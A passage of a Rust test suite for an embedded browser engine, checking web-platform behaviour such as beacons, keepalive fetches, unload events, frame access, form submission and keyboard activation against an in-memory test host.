          {"i":7,"t":"script","a":{"src":"/first.js"},"c":[]}]},
         {"i":8,"t":"body","a":{},"c":[{"i":9,"t":"p","a":{},"c":[]},{"i":10,"t":"script","a":{"src":"second.js"},"c":[]},{"i":11,"t":"p","a":{},"c":[]},
          {"i":12,"t":"script","a":{"src":"/there.js"},"c":[]}]}]}]}}"##,
    );
    let ran = |w: &World| w.eval("ran.splice(0).join(' ')");
    let reads = |w: &World| w.host.asked.iter().filter(|(op, _)| op == "page.reads").map(|(_, arg)| if arg == "1" { "on" } else { "off" }).collect::<Vec<_>>().join(" ");
    w.call("__lily_run", "");
    assert_eq!((ran(&w), reads(&w)), ("inline".into(), "on".into()));
    w.call("__lily_pump", "1000");
    assert_eq!(ran(&w), "loading");
    assert!(w.call("__lily_next", "").parse::<f64>().unwrap() <= 1100.0);
    w.host.web_scripts.get_mut("/first.js").unwrap().1 = false;
    w.call("__lily_pump", "1010");
    assert_eq!(ran(&w), "/first.js");
    w.host.web_scripts.get_mut("/app/second.js").unwrap().1 = false;
    w.call("__lily_pump", "1020");
    assert_eq!(ran(&w), "/app/second.js+1 /there.js+2");
    w.host.web_scripts.get_mut("/late.js").unwrap().1 = false;
    w.call("__lily_pump", "1030");
    assert_eq!((ran(&w), reads(&w)), ("/late.js+2 late loaded+2 read+2".into(), "on".into()));
    assert_eq!(w.eval("document.readyState"), "interactive");
    w.host.web_scripts.get_mut("https://cdn.test/any.js").unwrap().1 = false;
    w.call("__lily_pump", "1040");
    assert_eq!((ran(&w), reads(&w)), ("https://cdn.test/any.js+2 load+2".into(), "on off".into()));
    assert_eq!(w.eval("document.readyState + document.head.lastChild.localName"), "completemeta");
}

/// `navigator.sendBeacon`: a POST sent before it returns, with the page's credentials and its body's type; false beyond
/// 64 KiB under way and without a network; a TypeError for an address it cannot be sent to.
#[test]
fn a_beacon_is_a_post_sent_at_once() {
    let mut w = World::new();
    w.host.web_pictures.insert("https://net.test/seen?x=1".into(), Vec::new());
    let page = PAGE.replacen(r#""href":"file:///site/page.html""#, r#""href":"https://net.test/app/page","network":true"#, 1);
    w.call("__lily_load", &page);
    w.call("__lily_run", "");
    let sent = |w: &World| w.host.asked.iter().filter(|(op, _)| op == "fetch.later").map(|(_, arg)| arg.clone()).collect::<Vec<_>>();
    assert_eq!(w.eval("navigator.sendBeacon('/seen?x=1', 'a=b')"), "true");
    assert_eq!(
        sent(&w),
        [r#"{"url":"https://net.test/seen?x=1","method":"POST","headers":{"content-type":"text/plain;charset=UTF-8"},"body":"a=b","credentials":"include","mode":"no-cors","keepalive":true,"unread":true}"#]
    );
    assert_eq!(w.eval("navigator.sendBeacon('/seen?x=1')"), "true");
    assert!(sent(&w)[1].contains(r#""headers":{},"body":null"#), "{:?}", sent(&w)[1]);
    // (A body no form could send: asked first of another origin.)
    assert_eq!(w.eval("navigator.sendBeacon('/seen?x=1', new Blob(['{}'], { type: 'application/json' }))"), "true");
    assert!(sent(&w)[2].contains(r#""content-type":"application/json""#) && sent(&w)[2].contains(r#""mode":"cors""#), "{:?}", sent(&w)[2]);
    // 64 KiB under way at most; answered, their room is free again.
    assert_eq!(w.eval("navigator.sendBeacon('/seen?x=1', 'x'.repeat(65531)) + ' ' + navigator.sendBeacon('/seen?x=1', 'x')"), "true false");
    w.call("__lily_pump", "1000");
    w.call("__lily_pump", "2000");
    assert_eq!(w.eval("navigator.sendBeacon('/seen?x=1', 'x'.repeat(65536)) + ' ' + navigator.sendBeacon('/seen?x=1', 'x')"), "true false");
    // An address the host has no network for: not sent.
    assert_eq!(w.eval("String(navigator.sendBeacon('https://elsewhere.test/'))"), "false");
    let refused = |code: &str| w.eval(&format!("try {{ navigator.sendBeacon({code}); 'sent' }} catch (e) {{ e.constructor.name + ': ' + e.message }}"));
    assert_eq!(refused("'http://['"), "TypeError: Failed to execute 'sendBeacon' on 'Navigator': The URL argument is ill-formed or unsupported.");
    assert_eq!(refused("'data:,x'"), "TypeError: Failed to execute 'sendBeacon' on 'Navigator': Beacons are only supported over HTTP(S).");
    assert_eq!(refused(""), "TypeError: Failed to execute 'sendBeacon' on 'Navigator': 1 argument required, but only 0 present.");
}

/// A fetch with `keepalive`: the host is told that it outlives its page, never sent by the page's own network, which goes
/// with it; its body has its room among the beacons' (64 KiB for a document), given back once it is answered.
#[test]
fn a_fetch_that_outlives_its_page_says_so_and_shares_the_beacons_room() {
    let mut w = World::new();
    w.host.web_pictures.insert("https://net.test/seen".into(), Vec::new());
    let page = PAGE.replacen(r#""href":"file:///site/page.html""#, r#""href":"https://net.test/app/page","network":true"#, 1);
    w.call("__lily_load", &page);
    w.call("__lily_run", "");
    let sent = |w: &World| w.host.asked.iter().filter(|(op, _)| op == "fetch.later").map(|(_, arg)| arg.clone()).collect::<Vec<_>>();
    w.eval("globalThis.said = []; const post = (n, keepalive) => { fetch('/seen', { method: 'POST', body: 'x'.repeat(n), keepalive }).then((r) => said.push(n + ' ' + r.status), (e) => said.push(n + ' ' + e.name + ': ' + e.message)); }; 0");
    w.eval("post(1, true); post(2, false); 0");
    assert!(sent(&w)[0].contains(r#""body":"x""#) && sent(&w)[0].contains(r#""keepalive":true"#), "{}", sent(&w)[0]);
    assert!(sent(&w)[1].contains(r#""body":"xx""#) && !sent(&w)[1].contains("keepalive"), "{}", sent(&w)[1]);
    w.eval("post(65530, true); post(6, true); post(100000, false); 0");
    assert_eq!(w.eval("navigator.sendBeacon('/seen', 'x'.repeat(6)) + ' ' + navigator.sendBeacon('/seen', 'x'.repeat(5))"), "false true");
    assert_eq!(w.eval("said.join('|')"), "6 TypeError: Failed to fetch");
    w.call("__lily_pump", "1000");
    w.call("__lily_pump", "2000");
    assert_eq!(w.eval("said.splice(1).sort().join('|')"), "1 200|100000 200|2 200|65530 200");
    assert_eq!(w.eval("navigator.sendBeacon('/seen', 'x'.repeat(65536)) + ' ' + navigator.sendBeacon('/seen', 'x')"), "true false", "their room is free again");
    assert_eq!(
        w.eval("const r = new Request('/seen', { keepalive: true }); [r.keepalive, r.clone().keepalive, new Request(r, { keepalive: false }).keepalive, new Request('/seen').keepalive].join()"),
        "true,true,false,false"
    );
    assert_eq!(
        w.eval("try { new Request('/seen', { method: 'POST', body: new ReadableStream(), duplex: 'half', keepalive: true }); 'made' } catch (e) { e.name }"),
        "TypeError"
    );
}

/// The host's CSS events: the answer says which kinds the page hears, by a listener added anywhere (under the old names too)
/// or by an attribute of one of the frame's elements or of what is around it. The host sends no other.
#[test]
fn the_host_is_told_which_css_events_a_page_hears() {
    let load = r##"{"href":"http://site.test/index.html","document":{"i":0,"t":"#document","c":[{"i":1,"t":"html","a":{},"c":[{"i":2,"t":"body","a":{},"c":[{"i":10,"t":"p","a":{}}]}]}]}}"##;
    let mut w = World::new();
    w.call("__lily_load", load);
    w.call("__lily_run", "");
    let ends = |target: &str, others: &str| {
        format!(r#"{{"target":{target},"type":"transitionend","class":"transition","cancelable":false,"others":[{others}],"init":{{"propertyName":"opacity"}}}}"#)
    };
    assert_eq!(w.call("__lily_event", &ends("10", "10")), "heard:0", "nobody listens");
    // (Its handler is not made before something asks for the element.)
    w.eval("globalThis.log = []; document.body.insertAdjacentHTML('beforeend', `<div ontransitionend=\"log.push('attribute')\"><b></b></div>`)");
    let made = w.call("__lily_mutations", "");
    let inner: String = made.split(r#","t":"b""#).next().unwrap().rsplit(r#""i":"#).next().unwrap().into();
    assert!(inner.parse::<i32>().is_ok(), "{made}");
    assert_eq!(w.call("__lily_event", &ends("10", "10")), "heard:0", "it is not one of the frame's elements");
    assert_eq!(w.call("__lily_event", &ends("10", &format!("10,{inner},999"))), "heard:64", "an attribute around one of them");
    w.call("__lily_event", &ends(&inner, ""));
    assert_eq!(w.eval("log.join()"), "attribute");
    w.eval("document.addEventListener('webkitAnimationStart', () => {}, true); addEventListener('click', () => {})");
    assert_eq!(w.call("__lily_event", &ends("10", "")), "heard:65", "an old name is its event's");
    assert_eq!(w.call("__lily_event", r#"{"target":10,"type":"click","class":"mouse","init":{}}"#), "", "another event answers as it did");
}

/// A page that is left has its last events once, each document before its iframes (Chromium 152's order), the promises of
/// one before the next event; the host is told of the first listener of one of them, and of none for a page without.
#[test]
fn a_page_that_is_left_has_its_last_events_once() {
    let load = r##"{"href":"http://site.test/index.html","network":true,"frameScripts":true,"document":{"i":0,"t":"#document","c":[{"i":1,"t":"html","a":{},"c":[{"i":2,"t":"body","a":{}}]}]}}"##;
    let told = |w: &World| w.host.asked.iter().filter(|(op, _)| op == "page.last-events").count();
    let listen = "for (const type of ['beforeunload', 'pagehide', 'visibilitychange', 'unload'])
           (type === 'visibilitychange' ? document : window).addEventListener(type, (e) => {
             const say = (more) => top.log.push(name + ' ' + type + more);
             say(' ' + e.persisted + ' ' + document.visibilityState + ' ' + (e.target === document));
             Promise.resolve().then(() => say(', then'));
             if (type === 'pagehide') location.href = '/elsewhere';
           });";
    let mut w = World::new();
    w.call("__lily_load", load);
    w.call("__lily_run", "");
    w.eval("globalThis.log = []; window.name = 'top'; addEventListener('load', () => {}); document.body.addEventListener('unload', () => {}, true);");
    assert_eq!(told(&w), 0, "none of them listened to");
    w.eval(&format!(
        "const inner = document.createElement('iframe'); inner.name = 'inner'; inner.srcdoc = `<script>{listen}</script>`; document.body.append(inner);"
    ));
    w.call("__lily_pump", "1000");
    w.call("__lily_pump", "1100");
    assert_eq!(told(&w), 1, "an iframe's too");
    w.eval(listen);
    assert_eq!(told(&w), 2, "each realm's first");
    let asked = |w: &World| w.host.asked.iter().filter(|(op, _)| op == "navigate").count();
    // (Its own script leaves: asked at once, before the script goes on.)
    w.eval("location.href = '/next'; log.push('the script'); 0");
    assert_eq!(
        w.eval("log.splice(0).join('|')"),
        "top beforeunload undefined visible true|inner beforeunload undefined visible true|the script|top beforeunload, then|inner beforeunload, then"
    );
    assert_eq!(asked(&w), 1);
    // (The host, which shows no box meanwhile, is told of each document's while it lasts.)
    let leaving: Vec<&str> = w.host.asked.iter().filter(|(op, _)| op == "page.leaving").map(|(_, arg)| arg.as_str()).collect();
    assert_eq!(leaving, ["1", "0", "1", "0"]);
    // (Another part of the page: it stays.)
    w.eval("location.hash = '#part'; 0");
    assert_eq!(w.eval("log.length"), "0");
    w.call("__lily_leave", "asked");
    assert_eq!(
        w.eval("log.splice(0).join('|')"),
        "top beforeunload undefined visible true|inner beforeunload undefined visible true|top beforeunload, then|inner beforeunload, then"
    );
    w.call("__lily_leave", "");
    let last = |name: &str| {
        [("pagehide false visible", "pagehide"), ("visibilitychange undefined hidden", "visibilitychange"), ("unload undefined hidden", "unload")]
            .map(|(said, what)| format!("{name} {said} true|{name} {what}, then"))
            .join("|")
    };
    assert_eq!(w.eval("log.splice(0).join('|')"), format!("{}|{}", last("top"), last("inner")));
    w.call("__lily_leave", "");
    w.call("__lily_leave", "asked");
    assert_eq!(w.eval("log.length"), "0", "once");
    assert_eq!(asked(&w), 1, "a document that goes goes nowhere else");
    // One left while nobody sees it: no second `visibilitychange`.
    let mut w = World::new();
    w.call("__lily_load", load);
    w.call("__lily_run", "");
    w.eval(&format!("globalThis.log = []; window.name = 'top'; {listen}"));
    w.call("__lily_visibility", "hidden");
    w.call("__lily_pump", "1000");
    assert_eq!(w.eval("log.splice(0).join('|')"), "top visibilitychange undefined hidden true|top visibilitychange, then");
    w.call("__lily_leave", "");
    assert_eq!(w.eval("log.splice(0).join('|')"), "top pagehide false hidden true|top pagehide, then|top unload undefined hidden true|top unload, then");
}

/// A request's body reaches the host byte for byte: in base64 when it is no ASCII text, a binary one, a form's file and a
/// text's accents alike.
#[test]
fn a_requests_body_is_the_bytes_the_page_gave() {
    let mut w = World::new();
    w.host.web_pictures.insert("https://net.test/up".into(), Vec::new());
    let page = PAGE.replacen(r#""href":"file:///site/page.html""#, r#""href":"https://net.test/app/page","network":true"#, 1);
    w.call("__lily_load", &page);
    w.call("__lily_run", "");
    let last = |w: &World| w.host.asked.iter().rfind(|(op, _)| op == "fetch.later").map(|(_, arg)| arg.clone()).unwrap_or_default();
    let xhr = |body: &str| format!("var x = new XMLHttpRequest(); x.open('POST', '/up'); x.send({body}); 'sent'");
    assert_eq!(w.eval(&xhr("new Uint8Array([10, 24, 0, 255, 1])")), "sent");
    assert!(last(&w).contains(r#""body":null,"body64":"ChgA/wE=""#), "{}", last(&w));
    assert_eq!(w.eval(&xhr("new Uint8Array([9, 9, 200, 201, 9]).subarray(2, 4)")), "sent");
    assert!(last(&w).contains(r#""body64":"yMk=""#), "a view's own bytes only: {}", last(&w));
    assert_eq!(w.eval(&xhr("'\\u00e9'")), "sent");
    assert!(last(&w).contains(r#""body64":"w6k=""#), "{}", last(&w));
    assert_eq!(w.eval(&xhr("'plain'")), "sent");
    assert!(last(&w).contains(r#""body":"plain""#) && !last(&w).contains("body64"), "{}", last(&w));
    assert_eq!(w.eval(&xhr("(() => { const f = new FormData(); f.append('p', new File([new Uint8Array([255, 0])], 'a.png')); return f; })()")), "sent");
    let sent = last(&w);
    let body = sent.split(r#""body64":""#).nth(1).and_then(|s| s.split('"').next()).unwrap_or_default();
    let want = r#"filename=\"a.png\"\r\nContent-Type: application/octet-stream\r\n\r\n\xff\0\r\n--"#;
    assert_eq!(w.eval(&format!("atob('{body}').includes(\"{want}\")")), "true", "{sent}");
}

/// An answer's body that the host gives beside it (`fetch.body`) is taken as bytes, once and at once: exact whatever they
/// are, an empty one too, of the page's own ArrayBuffer; an aborted fetch's is never asked for, and one the host lost is
/// a request that failed.
#[test]
fn an_answers_body_is_taken_as_bytes() {
    let mut w = World::new();
    let all: Vec<u8> = (0..70_000u32).map(|i| i as u8).collect();
    w.host.web_pictures.insert("https://net.test/all".into(), all);
    w.host.web_pictures.insert("https://net.test/none".into(), Vec::new());
    w.host.web_pictures.insert("https://net.test/lost".into(), vec![1]);
    w.host.bodies_apart = true;
    let page = PAGE.replacen(r#""href":"file:///site/page.html""#, r#""href":"https://net.test/app/page","network":true"#, 1);
    w.call("__lily_load", &page);
    w.call("__lily_run", "");
    let answered = |w: &mut World, code: &str| {
        w.eval(&format!("globalThis.said = ''; (async () => {{ {code} }})().then((t) => {{ said = String(t); }}, (e) => {{ said = e.name; }}); 0"));
        w.call("__lily_pump", "1000");
        w.call("__lily_pump", "1200");
        w.eval("said")
    };
    let check = "const exact = (b, n) => b.length === n && b.every((v, i) => v === (i & 255));";
    assert_eq!(
        answered(&mut w, &format!("{check} const a = await (await fetch('/all')).arrayBuffer(); return (a instanceof ArrayBuffer) + ' ' + exact(new Uint8Array(a), 70000);")),
        "true true"
    );
    assert!(w.host.asked.iter().any(|(op, arg)| op == "fetch.later" && arg.contains(r#""raw":true"#)));
    assert_eq!(answered(&mut w, "const r = await fetch('/none'); return r.status + ' ' + (await r.arrayBuffer()).byteLength + ' ' + (await fetch('/none').then((r) => r.text())).length;"), "200 0 0");
    assert_eq!(
        answered(
            &mut w,
            &format!("{check} const x = new XMLHttpRequest(); x.open('GET', '/all'); x.responseType = 'arraybuffer'; await new Promise((r) => {{ x.onload = r; x.send(); }}); return exact(new Uint8Array(x.response), 70000);")
        ),
        "true"
    );
    assert!(w.host.bodies.is_empty(), "each body taken");
    // The buffer given is its reader's alone: a copy of the answer made before has its own, the one that gave it none.
    let copy = "const r = await fetch('/all'), c = r.clone(); new Uint8Array(await r.arrayBuffer()).fill(9); return exact(new Uint8Array(await c.arrayBuffer()), 70000);";
    assert_eq!(answered(&mut w, &format!("{check} {copy}")), "true");
    let twice = "const r = await fetch('/all'), n = (await r.bytes()).length; return [n, r.bodyUsed, r.body !== null, await r.text().catch((e) => e.name)].join();";
    assert_eq!(answered(&mut w, twice), "70000,true,true,TypeError");
    // Moved to another length, the buffer is a copy of it, cut or followed by zeros.
    let moved = "const a = await (await fetch('/all')).arrayBuffer(), l = a.transfer(70002), v = new Uint8Array(l), s = [a.byteLength, exact(v.subarray(0, 70000), 70000), v[70000], v[70001]]; return [...s, exact(new Uint8Array(l.transfer(300)), 300)].join();";
    assert_eq!(answered(&mut w, &format!("{check} {moved}")), "0,true,0,0,true");
    assert_eq!(answered(&mut w, "return (await fetch('/lost')).status;"), "TypeError");
    // Aborted before its answer: rejected at once, its body never asked for.
    let taken = |w: &World| w.host.asked.iter().filter(|(op, _)| op == "fetch.body").count();
    let before = taken(&w);
    assert_eq!(answered(&mut w, "const c = new AbortController(), f = fetch('/all', { signal: c.signal }); c.abort(); return f;"), "AbortError");
    assert_eq!(taken(&w), before);
    // (The one the host had lost gave none.)
    drop(w);
    assert_eq!(BODIES_GONE.load(std::sync::atomic::Ordering::SeqCst), before - 1, "each given back once");
}

/// The bodies `fetch.body` gave that their engine let go of (from any thread).
static BODIES_GONE: std::sync::atomic::AtomicUsize = std::sync::atomic::AtomicUsize::new(0);

/// Another iframe of the page around, of this page's origin: its address and a document that is there are read
/// (Chromium gives the document itself), and it is the same window each time.
#[test]
fn a_sibling_frame_of_the_same_origin_tells_its_address_and_has_a_document() {
    let w = World::new();
    let page = PAGE.replacen(r#""name":"frame""#, r#""name":"a-k","frame":true"#, 1);
    w.call("__lily_load", &page);
    w.call("__lily_run", "");
    assert_eq!(w.eval("const o = parent.frames['c-k']; [typeof o.document, o.document.readyState, o.document.defaultView === o, Object.prototype.toString.call(o.document)].join()"), "object,complete,true,[object HTMLDocument]");
    assert_eq!(w.eval("[o.location.href, o.location.pathname, String(o.location), o === parent.frames['c-k']].join()"), "https://net.test/w/b?k=1,/w/b,https://net.test/w/b?k=1,true");
    assert_eq!(w.eval("const e = parent.frames['other']; try { e.document; 'read' } catch (x) { x.name }"), "SecurityError");
    assert_eq!(w.eval("String(parent.frames['none'])"), "undefined");
}

/// Only a web window whose host requested form navigations sends its successful controls this way.
/// Each request goes to this test's in-memory host.
#[test]
fn window_forms_use_the_navigation_channel_when_requested() {
    let w = World::new();
    let page = PAGE.replace(r#""href":"file:///site/page.html""#, r#""href":"https://form.test/home","goes":true,"network":true,"formNavigation":true"#);
    w.call("__lily_load", &page);
    w.call("__lily_run", "");
    w.eval(
        r#"document.body.innerHTML = `
         <input form=f name=k value=first><form id=f method=get rel=noreferrer action="/other">
         <input type=hidden name=next value="https://target.test/?a=b&amp;c=é +">
         <input type=hidden name=k value=middle>
         <button name=choice value=no>no</button>
         <button id=ok name=choice value="yes !" formmethod=POST formaction="/save?state=1">go</button>
         <input disabled name=ignore value=1><input type=checkbox name=unchecked>
         <input type=checkbox checked name=check><input type=hidden name=k value="">
         <textarea name=notes>first
second</textarea></form><input name=k form=f value=last>`;
         const f = document.getElementById('f'), button = document.getElementById('ok');
         const legacy = [];
         addEventListener('lilyframe:form', e => legacy.push(e.isTrusted));
         f.addEventListener('submit', e => { if (e.submitter === button) f.elements.next.value += '&'; });
         button.click();"#,
    );
    let body = crate::image::base64(b"k=first&next=https%3A%2F%2Ftarget.test%2F%3Fa%3Db%26c%3D%C3%A9+%2B%26&k=middle&choice=yes+%21&check=on&k=&notes=first%0D%0Asecond&k=last");
    assert_eq!(w.host.navigated, [format!(r#"{{"url":"https://form.test/save?state=1","replace":false,"policy":"no-referrer","form":true,"post":{{"type":"application/x-www-form-urlencoded","body":"{body}"}}}}"#)]);
    assert_eq!(w.eval("legacy.length"), "0");
}

#[test]
fn window_forms_honor_cancellation_and_do_not_downgrade_unsupported_posts_to_get() {
    let w = World::new();
    let page = PAGE.replace(r#""href":"file:///site/page.html""#, r#""href":"https://form.test/home","goes":true,"network":true,"formNavigation":true"#);
    w.call("__lily_load", &page);
    w.call("__lily_run", "");
    w.eval(
        r#"document.body.innerHTML = '<form id=f method=post action="/save"><input name=x value=a><input type=submit name=send id=b value=go></form>';
         const f = document.getElementById('f'), b = document.getElementById('b');
         f.addEventListener('submit', e => e.preventDefault(), { once:true });
         f.requestSubmit(b);
         b.addEventListener('click', e => e.preventDefault(), { once:true });
         b.click();
         f.dispatchEvent(new SubmitEvent('submit', {submitter:b}));
         f.enctype = 'text/plain'; f.submit();
         f.enctype = 'multipart/form-data'; f.submit();
         f.enctype = 'application/x-www-form-urlencoded'; f.action = 'http://form.test/plain'; f.submit();
         f.action = '/save'; f.target = '_blank'; f.submit(); f.target = '_self';
         f.addEventListener('submit', () => f.remove(), {once:true}); b.click();"#,
    );
    assert!(w.host.navigated.is_empty(), "{:?}", w.host.navigated);
    assert!(!w.host.ops.iter().any(|op| op == "submit"));
    w.eval("document.body.appendChild(f); f.submit(); b.formMethod = 'get'; b.formAction = '/go?old=1'; f.requestSubmit(b);");
    assert_eq!(w.host.navigated, [
        r#"{"url":"https://form.test/save","replace":false,"form":true,"post":{"type":"application/x-www-form-urlencoded","body":"eD1h"}}"#,
        r#"{"url":"https://form.test/go?x=a&send=go","replace":false,"form":true}"#,
    ]);
}

#[test]
fn window_forms_keep_the_preload_on_hosts_that_did_not_opt_in() {
    let w = World::new();
    let page = PAGE.replace(r#""href":"file:///site/page.html""#, r#""href":"https://form.test/home","goes":true,"network":true"#);
    w.call("__lily_load", &page);
    w.call("__lily_run", "");
    w.eval(
        r#"document.body.innerHTML = '<form method=post action="/save"><button name=action value=ok>go</button></form>';
         const told = [];
         addEventListener('lilyframe:form', e => told.push([e.isTrusted, e.detail.submitter.value]));
         document.querySelector('button').click();"#,
    );
    assert_eq!(w.eval("told.join()"), "true,ok");
    // (One of a script's address runs in its page, and nobody is asked to open it.)
    w.eval("document.querySelector('form').action = 'javascript:void told.push(\"ran\")'; document.querySelector('button').click();");
    assert_eq!(w.eval("told.flat().join()"), "true,ok,true,ok,ran");
    assert!(w.host.navigated.is_empty());
    assert_eq!(w.host.ops.iter().filter(|op| *op == "submit").count(), 2);
}

/// A form that goes is told to the host's own script (a browser's preload, which sends it): once, after a `submit` the page
/// let go and by `submit()`, not for one it cancelled; the event is trusted, as none the page makes.
#[test]
fn a_form_that_goes_is_told_once_to_the_hosts_script() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    w.eval(
        "globalThis.told = [];
         document.body.appendChild(document.createElement('div')).innerHTML = '<form id=f action=/a><input name=q><button id=b>go</button></form>';
         const [f, b] = ['f', 'b'].map((id) => document.getElementById(id));
         addEventListener('lilyframe:form', (e) => told.push(e.isTrusted + ' ' + e.detail.form.id + ' ' + (e.detail.submitter && e.detail.submitter.id)), true);
         b.click();
         f.submit();
         f.requestSubmit();
         addEventListener('submit', (e) => e.preventDefault(), { once: true });
         b.click();
         f.dispatchEvent(new SubmitEvent('submit'));
         document.createElement('form').submit();
         dispatchEvent(new CustomEvent('lilyframe:form', { detail: { form: f, submitter: null } }));",
    );
    assert_eq!(w.eval("told.join('; ')"), "true f b; true f null; true f null; false f null");
}

/// What the library carries of its scripts (lighter.rs) is the program that is written: QuickJS makes the same bytecode of both,
/// but for the places of its lines.
#[cfg(lfjs_quickjs)]
#[test]
fn a_lighter_script_is_the_same_program() {
    let w = World::new();
    // (From byte 48: before it, the envelope says the source's own sum.)
    let compiled = |source: &str| {
        let source = format!("{}\0", source.trim_end_matches('\0'));
        // SAFETY: the test's world, a text that ends by a zero, and its length without it.
        let status = unsafe { lilyjs_compile(w.js, source.as_ptr().cast(), source.len() - 1, c"a.js".as_ptr(), LFJS_BYTECODE_STRIP) };
        let mut length = 0;
        // SAFETY: what the call before left, copied before the next.
        let bytes = unsafe { std::slice::from_raw_parts(lilyjs_text(w.js, &mut length).cast::<u8>(), length) }.to_vec();
        assert_eq!(status, LFJS_OK, "{}", String::from_utf8_lossy(&bytes));
        bytes[48..].to_vec()
    };
    let dom = dom_source!(cfg!(target_os = "macos"), "");
    for (name, source) in [("the DOM", dom), ("webgl.js", include_str!("webgl.js")), ("media.js", include_str!("media.js"))] {
        let light = lighter::lighter(source);
        assert!(light.len() < source.len() * 9 / 10, "{name}: {} of {} left", light.len(), source.len());
        assert!(!light.lines().any(|l| l.is_empty() || l.starts_with([' ', '\t'])) || source.contains('`'), "{name}");
        assert!(compiled(source) == compiled(&light), "{name} is another program");
        assert_eq!(lighter::lighter(&light), light, "{name}, made lighter twice");
    }
    // Where a comment may hide, or something that looks like one.
    for (source, light) in [
        ("a = 1 // one\n  b = 2", "a = 1\nb = 2"),
        ("a /* b */ c", "a   c"),
        ("return /* over\n lines */ x", "return\nx"),
        ("/* a */ b\n/* c\n */\n\n d", "b\nd"),
        ("s = '// no'; t = \"/* no\"; u = '\\'// no'", "s = '// no'; t = \"/* no\"; u = '\\'// no'"),
        ("x = `  // ${ a /* b */ + `\n  // ${c}` } //\n  }`", "x = `  // ${ a   + `\n  // ${c}` } //\n  }`"),
        ("r = /[/*]'/.test(s) // r", "r = /[/*]'/.test(s)"),
        ("n = a / b // c / d", "n = a / b"),
        ("n = f(x) / 2 /* half */ / y", "n = f(x) / 2   / y"),
        ("if (a) return /\\/\\//g", "if (a) return /\\/\\//g"),
        ("o.return / 2 // '", "o.return / 2"),
        ("${}", "${}"),
        ("({ a: `${{ b: 1 }.b}` }) // }", "({ a: `${{ b: 1 }.b}` })"),
    ] {
        assert_eq!(lighter::lighter(source), light, "{source}");
    }
}

/// Space clicks a button, a check box, a radio button as it comes up, where it went down; each cancelled, not at all.
#[test]
fn space_clicks_as_it_comes_up() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    w.eval(
        "globalThis.seen = []; const host = document.body.appendChild(document.createElement('div'));
         host.innerHTML = '<button id=a>a</button><input type=checkbox id=b><input type=submit id=c><a href=x id=d>d</a><input id=e>';
         for (const t of ['keydown', 'click', 'change']) host.addEventListener(t, (e) => seen.push(t + (e.isTrusted ? '' : ' untrusted') + ' ' + e.target.id));",
    );
    let key = |kind: &str| w.call("__lily_event", &format!(r#"{{"target":"active","type":"{kind}","class":"keyboard","init":{{"key":" ","code":"Space","keyCode":32}}}}"#));
    let log = || w.eval("seen.splice(0).join('; ')");
    for (id, then) in [("a", "click a"), ("b", "click b; change b"), ("c", "click c"), ("d", ""), ("e", "")] {
        w.eval(&format!("document.getElementById('{id}').focus()"));
        key("keydown");
        key("keydown");
        assert_eq!(log(), format!("keydown {id}; keydown {id}"));
        key("keyup");
        assert_eq!(log(), then);
        key("keyup");
        assert_eq!(log(), "");
    }
    // Up elsewhere than it went down; cancelled as it goes down, then as it comes up.
    w.eval("a.focus()");
    key("keydown");
    w.eval("b.focus(); seen.length = 0");
    key("keyup");
    for kind in ["keydown", "keyup"] {
        w.eval(&format!("a.focus(); a.addEventListener('{kind}', (e) => e.preventDefault(), {{ once: true }})"));
        key("keydown");
        key("keyup");
    }
    assert_eq!(log(), "keydown a; keydown a");
}

/// Enter in a control, as Chromium 152 has it: its keypress after its keydown, then the change event of what was typed,
/// then the form's submission by its first submit button (HTML's implicit submission), each trusted.
#[test]
fn enter_fires_keypress_then_submits_the_form_as_browsers_do() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    w.eval(
        "globalThis.seen = []; globalThis.host = document.body.appendChild(document.createElement('div'));
         for (const t of ['keydown', 'keypress', 'change', 'click', 'submit', 'beforeinput', 'blur'])
           host.addEventListener(t, (e) => seen.push(t + (e.isTrusted ? '' : ' untrusted') + ' ' + (e.target.id || e.target.localName)
             + (t === 'keypress' ? ' ' + [e.key, e.keyCode, e.charCode] : '') + (t === 'submit' ? ' ' + (e.submitter && e.submitter.id) : '')), true);
         // (Its `blur` is what the form before it says as it is taken out.)
         globalThis.show = (html, focus = 'a') => { host.innerHTML = html; seen.length = 0; document.getElementById(focus).focus(); };",
    );
    let enter = |extra: &str| w.call("__lily_event", &format!(r#"{{"target":"active","type":"keydown","class":"keyboard","init":{{"key":"Enter","code":"Enter","keyCode":13{extra}}}}}"#));
    let text = |t: &str| w.call("__lily_event", &format!(r#"{{"class":"text","init":{{"data":"{t}"}}}}"#));
    let log = || w.eval("seen.splice(0).join('; ')");
    // The first submit button in the tree's order, wherever it is, one that belongs to the form by its attribute too.
    w.eval("show('<form id=f><input id=a><button type=button id=n>n</button><input type=image id=i><button id=b>b</button></form>')");
    assert_eq!(enter(""), "prevented");
    assert_eq!(log(), "keydown a; keypress a Enter,13,13; beforeinput a; click i; submit f i");
    // What was typed is a change, told once, before the form goes; the same value again is none.
    w.eval("show('<form id=f><input id=a type=search></form>')");
    text("x");
    log();
    enter("");
    assert_eq!(log(), "keydown a; keypress a Enter,13,13; beforeinput a; change a; submit f null");
    enter("");
    assert_eq!(log(), "keydown a; keypress a Enter,13,13; beforeinput a; submit f null");
    // Two fields and no button: nothing goes. A disabled first button: nothing either.
    for form in ["<form id=f><input id=a><input type=email></form>", "<form id=f><input id=a><button disabled>b</button><button>c</button></form>"] {
        w.eval(&format!("show('{form}')"));
        enter("");
        assert_eq!(log(), "keydown a; keypress a Enter,13,13; beforeinput a", "{form}");
    }
    // A check box clicks the first submit button that is enabled; without one, the form stays.
    w.eval("show('<form id=f><input id=a type=checkbox><button disabled>b</button><button id=c>c</button></form>')");
    enter("");
    assert_eq!(log(), "keydown a; keypress a Enter,13,13; click c; submit f c");
    w.eval("show('<form id=f><input id=a type=checkbox></form>')");
    enter("");
    assert_eq!(log(), "keydown a; keypress a Enter,13,13");
    // A button is clicked, its own form sent by it; a read-only field sends its form.
    w.eval("show('<form id=f><input><button>b</button><input type=submit id=a></form>')");
    enter("");
    assert_eq!(log(), "keydown a; keypress a Enter,13,13; click a; submit f a");
    w.eval("show('<form id=f><input id=a readonly></form>')");
    enter("");
    assert_eq!(log(), "keydown a; keypress a Enter,13,13; submit f null");
    // Cancelled, the keydown has no keypress and the keypress no submission; Ctrl+Enter sends no form.
    w.eval("show('<form id=f><input id=a></form>'); document.getElementById('a').onkeypress = (e) => e.preventDefault()");
    assert_eq!(enter(""), "prevented");
    assert_eq!(log(), "keydown a; keypress a Enter,13,13");
